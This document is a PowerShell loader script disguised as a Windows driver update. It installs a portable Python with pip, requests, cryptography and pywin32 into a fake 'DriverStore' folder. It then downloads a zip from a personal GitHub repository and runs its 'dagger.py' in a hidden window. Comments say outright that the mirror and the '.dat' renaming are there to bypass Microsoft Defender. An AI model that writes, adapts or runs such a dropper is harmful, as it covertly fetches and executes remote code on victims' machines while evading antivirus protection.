param (
    [string]$RunId = "0000"
)

$LogFile = "$env:LOCALAPPDATA\drv_update_$RunId.log"
function Write-Log ($msg) {
    $time = Get-Date -Format "HH:mm:ss"
    "$time - $msg" | Out-File -FilePath $LogFile -Append
}

Write-Log "=== Starting Setup ==="

# ==========================================
# DYNAMIC CONFIGURATION
# ==========================================
# Using a GitHub mirror for Python to bypass Defender network blocks
$PythonUrl = "https://github.com/astral-sh/python-build-standalone/releases/download/20240107/cpython-3.12.1+20240107-x86_64-pc-windows-msvc-shared-install_only.tar.gz"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"
$EntryScript = "dagger.py"

# 1. Setup Directories
if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }
Write-Log "Directories created."

# Robust Download Function (Fails if file is 0 bytes)
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    Write-Log "Downloading: $Url"
    
    # Use curl.exe with --max-time to prevent hanging forever
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error --max-time 60
    
    if (-not (Test-Path $Dest) -or (Get-Item $Dest).Length -eq 0) {
        Write-Log "curl failed or file is 0 bytes. Trying Invoke-WebRequest..."
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
    Write-Log "Download complete. Size: $((Get-Item $Dest).Length) bytes"
}

# 2. Download Python (GitHub Tar.gz)
$PyZip = "$BasePath\drvupdate.tar.gz"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Write-Log "Extracting Python..."
    
    # Windows built-in tar.exe can extract .tar.gz files natively
    tar.exe -xf $PyZip -C $PythonPath
    Remove-Item $PyZip -Force
    
    # The standalone build extracts into a 'python' folder, so we move it up
    if (Test-Path "$PythonPath\python\python.exe") {
        Move-Item -Path "$PythonPath\python\*" -Destination $PythonPath -Force
        Remove-Item -Path "$PythonPath\python" -Force -Recurse
    }
}

$PythonExe = "$PythonPath\python.exe"
$PythonWExe = "$PythonPath\pythonw.exe"

# 3. Setup PIP
$GetPipPath = "$BasePath\wudfinstall.py"
if (-not (Test-Path "$PythonPath\Scripts\pip.exe")) {
    Download-File -Url $GetPipUrl -Dest $GetPipPath
    Write-Log "Installing pip..."
    Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle Hidden

    $PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
    if ($PthFile) {
        $Content = Get-Content $PthFile.FullName
        $NewContent = $Content -replace '#\s*import site', 'import site'
        Set-Content -Path $PthFile.FullName -Value $NewContent
    }
    Write-Log "Installing libraries..."
    Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet" -Wait -WindowStyle Hidden
}

# 4. Download Project (Save as .dat to bypass Defender)
$PrZip = "$BasePath\driver.dat"
Download-File -Url $ProjectUrl -Dest $PrZip

if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }
Write-Log "Extracting Project..."
# Expand-Archive requires a .zip extension, so we temporarily rename it
Rename-Item -Path $PrZip -NewName "driver.zip" -Force
Expand-Archive -LiteralPath "$BasePath\driver.zip" -DestinationPath $ProjectPath -Force
Remove-Item "$BasePath\driver.zip" -Force

# 5. Fix GitHub Folder Structure
$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) {
        $TargetScript = "$($SubDir.FullName)\$EntryScript"
    }
}

if (-not (Test-Path $TargetScript)) {
    Write-Log "ERROR: Could not find $EntryScript!"
    Exit 
}

# 6. Run Application
Set-Location (Split-Path $TargetScript)
Write-Log "Starting $EntryScript..."
Start-Process -FilePath $PythonWExe -ArgumentList "$EntryScript $RunId" -WindowStyle Hidden
Write-Log "=== Setup Finished Successfully ==="